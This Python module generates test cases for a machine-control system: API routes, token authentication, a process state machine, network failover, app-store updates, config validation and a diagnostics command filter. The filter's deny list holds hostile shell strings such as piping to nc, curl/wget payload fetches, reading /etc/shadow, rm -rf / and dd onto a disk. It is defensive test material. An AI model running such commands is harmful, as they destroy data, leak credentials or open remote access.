"""Realm 5 · Control & Integration — apps: Remote Mgmt, Process Control, App Store (800 cases).

  api_contract      80   20 endpoints x 4 HTTP methods
  auth             100   20 endpoints x 5 token states
  process_command  120   5 machine states x 6 commands x 4 operator contexts
  network_failover  60   3 current links x 20 link-health scenarios
  app_store        180   12 apps x 3 operations x 5 conditions
  config           120   40 settings x (valid, out of range, wrong type)
  command_filter   140   70 allowed diagnostics commands, 70 injection attempts
"""
from __future__ import annotations

import itertools

from genmachine import spec
from genmachine.cases import Case, rng_for

APP_REMOTE = "Remote Mgmt"
APP_PROCESS = "Process Control"
APP_STORE = "App Store"

METHODS = ["GET", "POST", "PUT", "DELETE"]
TOKEN_STATES = ["valid_admin", "viewer", "expired", "missing", "malformed"]
MALFORMED_TOKENS = [
    "gm1.admin",
    "not-a-token",
    "gm1.admin.9999999999.deadbeefdeadbeefdeadbeefdeadbeef",   # forged signature
    "Bearer gm1",
    "gm1.root.9999999999.00000000000000000000000000000000",    # unknown scope
]
CONTEXTS = {  # name: (role, guard door open)
    "operator": ("operator", False),
    "maintenance": ("maintenance", False),
    "viewer": ("viewer", False),
    "operator_guard_open": ("operator", True),
}
APPS = ["voice_assistant", "ocr_scanner", "object_detection", "anomaly_detect", "iot_monitor", "edge_ai_analytics",
        "data_dashboard", "machine_diagnostics", "remote_mgmt", "security_monitor", "process_control", "app_store"]
CONDITIONS = ["ok", "low_disk", "bad_signature", "network_loss", "downgrade"]
# Rollback reuses the cached previous package: it needs no download and no new disk space,
# and is a downgrade by design. It still verifies the cached package signature.
APPSTORE_OUTCOME = {
    "install": {"ok": "success", "low_disk": "insufficient_storage", "bad_signature": "signature_invalid",
                "network_loss": "download_failed", "downgrade": "downgrade_blocked"},
    "update": {"ok": "success", "low_disk": "insufficient_storage", "bad_signature": "signature_invalid",
               "network_loss": "download_failed", "downgrade": "downgrade_blocked"},
    "rollback": {"ok": "success", "low_disk": "success", "bad_signature": "signature_invalid",
                 "network_loss": "success", "downgrade": "success"},
}
SERVICES = ["genmachine-voice", "genmachine-vision", "genmachine-sensors", "genmachine-llm", "genmachine-agent",
            "genmachine-ui"]
HOSTS = ["10.0.0.1", "192.168.1.1", "8.8.8.8", "gateway.local", "ntp.factory.lan"]


def _slug(path: str) -> str:
    return path.strip("/").replace("/", "_")


# ── API contract and auth ────────────────────────────────────────────────────

def api_contract() -> list[Case]:
    cases = []
    for path, routes in spec.API_ROUTES.items():
        for method in METHODS:
            status = routes[method][0] if method in routes else 405
            cases.append(Case(f"r5-api-{_slug(path)}-{method}", 5, APP_REMOTE, "api_contract",
                              {"method": method, "path": path}, {"status": status}))
    return cases


def auth() -> list[Case]:
    cases = []
    for idx, (path, routes) in enumerate(spec.API_ROUTES.items()):
        method = next(iter(routes))
        status, scope = routes[method]
        for state in TOKEN_STATES:
            if state == "valid_admin":
                expected = status
            elif state == "viewer":
                expected = status if scope == "viewer" else 403
            else:
                expected = 401
            cases.append(Case(f"r5-auth-{_slug(path)}-{state}", 5, APP_REMOTE, "auth",
                              {"method": method, "path": path, "token_state": state,
                               "malformed": MALFORMED_TOKENS[idx % len(MALFORMED_TOKENS)]},
                              {"status": expected}))
    return cases


# ── Process state machine ────────────────────────────────────────────────────

def _expected_process(state: str, command: str, role: str, guard_open: bool) -> dict:
    """E-stop always wins; then the transition must exist; then the role; then the guard door."""
    if command == "estop":
        return {"allowed": True, "state": "estop", "reason": None}
    rule = spec.TRANSITIONS.get((state, command))
    if rule is None:
        return {"allowed": False, "state": state, "reason": "invalid_transition"}
    nxt, min_role, guarded = rule
    if spec.ROLE_RANK[role] < spec.ROLE_RANK[min_role]:
        return {"allowed": False, "state": state, "reason": "forbidden"}
    if guard_open and guarded:
        return {"allowed": False, "state": state, "reason": "guard_open"}
    return {"allowed": True, "state": nxt, "reason": None}


def process_command() -> list[Case]:
    cases = []
    for state, command, (ctx, (role, guard)) in itertools.product(
            spec.PROCESS_STATES, spec.PROCESS_COMMANDS, CONTEXTS.items()):
        cases.append(Case(f"r5-proc-{state}-{command}-{ctx}", 5, APP_PROCESS, "process_command",
                          {"state": state, "command": command, "role": role, "guard_open": guard},
                          _expected_process(state, command, role, guard)))
    return cases


# ── Network failover ─────────────────────────────────────────────────────────

def _expected_link(p: dict) -> str:
    f = spec.FAILOVER
    gbe_ok = p["gbe_up"] and p["gbe_loss"] < f["gbe_max_loss"]
    wifi_ok = p["wifi_up"] and p["wifi_loss"] < f["wifi_max_loss"] and p["wifi_rssi"] > f["wifi_min_rssi_dbm"]
    if gbe_ok and (p["current"] == "gbe" or p["gbe_stable_s"] >= f["gbe_stable_s"]):
        return "gbe"
    if wifi_ok:
        return "wifi"
    return "gbe" if gbe_ok else "offline"


def network_failover() -> list[Case]:
    cases = []
    for current in ("gbe", "wifi", "offline"):
        for i in range(20):
            r = rng_for("r5-net", current, i)
            p = {"current": current, "gbe_up": r.random() < 0.6, "gbe_loss": r.choice([0.0, 0.02, 0.08, 0.3]),
                 "gbe_stable_s": r.choice([5, 45]), "wifi_up": r.random() < 0.7,
                 "wifi_loss": r.choice([0.01, 0.06, 0.15]), "wifi_rssi": r.choice([-55, -70, -82])}
            cases.append(Case(f"r5-net-{current}-{i:02d}", 5, APP_REMOTE, "network_failover", p,
                              {"link": _expected_link(p)}))
    return cases


# ── App store ────────────────────────────────────────────────────────────────

def app_store() -> list[Case]:
    cases = []
    for app, op, cond in itertools.product(APPS, ("install", "update", "rollback"), CONDITIONS):
        r = rng_for("r5-store", app, op, cond)
        major, minor = r.randint(2, 9), r.randint(0, 9)
        if op == "install":
            installed, target = None, f"1.{major}.{minor}"
            if cond == "downgrade":
                installed = f"2.{major}.{minor}"
        elif op == "update":
            installed, target = f"1.{major}.{minor}", f"1.{major}.{minor + 1}"
            if cond == "downgrade":
                target = f"1.{major - 1}.{minor}"
        else:
            installed, target = f"1.{major}.{minor}", f"1.{major - 1}.{minor}"
        size = r.randint(20, 400)
        p = {"op": op, "app": app, "installed": installed, "target": target, "size_mb": size,
             "free_mb": size + r.randint(100, 4000), "signature_ok": True, "network_ok": True}
        if cond == "low_disk":
            p["free_mb"] = r.randint(0, size - 1)
        elif cond == "bad_signature":
            p["signature_ok"] = False
        elif cond == "network_loss":
            p["network_ok"] = False
        cases.append(Case(f"r5-store-{app}-{op}-{cond}", 5, APP_STORE, "app_store", p,
                          {"result": APPSTORE_OUTCOME[op][cond]}))
    return cases


# ── Configuration ────────────────────────────────────────────────────────────

def config() -> list[Case]:
    cases = []
    for key, schema in spec.CONFIG_SCHEMA.items():
        kind = schema[0]
        for variant in ("ok", "out_of_range", "wrong_type"):
            r = rng_for("r5-config", key, variant)
            if kind == "enum":
                choices = schema[1]
                value = {"ok": lambda: r.choice(choices), "out_of_range": lambda: "turbo",
                         "wrong_type": lambda: r.choice([1, True, None, [choices[0]]])}[variant]()
            else:
                lo, hi = schema[1], schema[2]
                if variant == "ok":
                    value = r.randint(lo, hi) if kind == "int" else round(r.uniform(lo, hi), 3)
                elif variant == "out_of_range":
                    step = max(1, (hi - lo) // 2) if kind == "int" else (hi - lo) / 2
                    value = hi + r.randint(1, step) if kind == "int" else round(hi + r.uniform(0.01, step), 3)
                    if r.random() < 0.5:
                        value = lo - (value - hi)
                else:
                    value = r.choice(["12", 1.5, True, None]) if kind == "int" else r.choice(["0.5", True, None, [0.5]])
            cases.append(Case(f"r5-config-{key}-{variant}", 5, APP_REMOTE, "config",
                              {"key": key, "value": value}, {"code": variant}))
    return cases


# ── Diagnostics command filter ───────────────────────────────────────────────

def _allowed_commands() -> list[str]:
    pool = [f"ping -c {n} {h}" for n in (1, 2, 3, 4, 5, 10) for h in HOSTS]
    pool += [f"systemctl status {s}" for s in SERVICES]
    pool += [f"journalctl -u {s} -n {n}" for s in SERVICES for n in (1, 50, 200, 1000)]
    pool += [f"journalctl -u {s} -n 100 --no-pager" for s in SERVICES]
    pool += ["df -h", "free -m", "uptime", "ip addr", "ip route", "sensors"]
    return pool[:70]


def _denied_commands() -> list[str]:
    injections = ["; rm -rf /", " && reboot", " | nc 10.0.0.9 4444", " > /etc/passwd", " $(id)", " `id`",
                  "\nreboot", " & curl http://10.0.0.9/x"]
    bases = ["ping -c 4 10.0.0.1", "systemctl status genmachine-voice", "uptime", "df -h",
             "journalctl -u genmachine-llm -n 100"]
    pool = [b + inj for b in bases for inj in injections]
    pool += [
        "systemctl stop genmachine-voice", "systemctl restart genmachine-llm", "systemctl disable genmachine-agent",
        "rm -rf /tmp/cache", "reboot", "shutdown -h now", "cat /etc/shadow", "curl http://10.0.0.9/payload",
        "wget http://10.0.0.9/payload", "bash -c id", "python3 -c 'import os'", "sh", "sudo uptime",
        "ping -c 100000 10.0.0.1", "ping -f 10.0.0.1", "ping -c 0 10.0.0.1", "ping 10.0.0.1",
        "journalctl -u sshd -n 100", "journalctl -u genmachine-voice -n 99999", "journalctl -f",
        "systemctl status sshd", "df -h /", "ip link set eth0 down", "free -m -s 1", "uptime --help",
        "ping -c 4 10.0.0.1 -I eth0", "ping -c 4 'evil;host'", "journalctl -u genmachine-voice -n -5",
        "nc -l 4444", "dd if=/dev/zero of=/dev/sda",
    ]
    return pool


def command_filter() -> list[Case]:
    allowed, denied = _allowed_commands(), _denied_commands()
    assert len(allowed) == 70 and len(denied) == 70, (len(allowed), len(denied))
    return ([Case(f"r5-cmd-allow-{i:02d}", 5, APP_REMOTE, "command_filter", {"command": c}, {"allowed": True})
             for i, c in enumerate(allowed)]
            + [Case(f"r5-cmd-deny-{i:02d}", 5, APP_REMOTE, "command_filter", {"command": c}, {"allowed": False})
               for i, c in enumerate(denied)])


def all_cases() -> list[Case]:
    return (api_contract() + auth() + process_command() + network_failover() + app_store() + config()
            + command_filter())
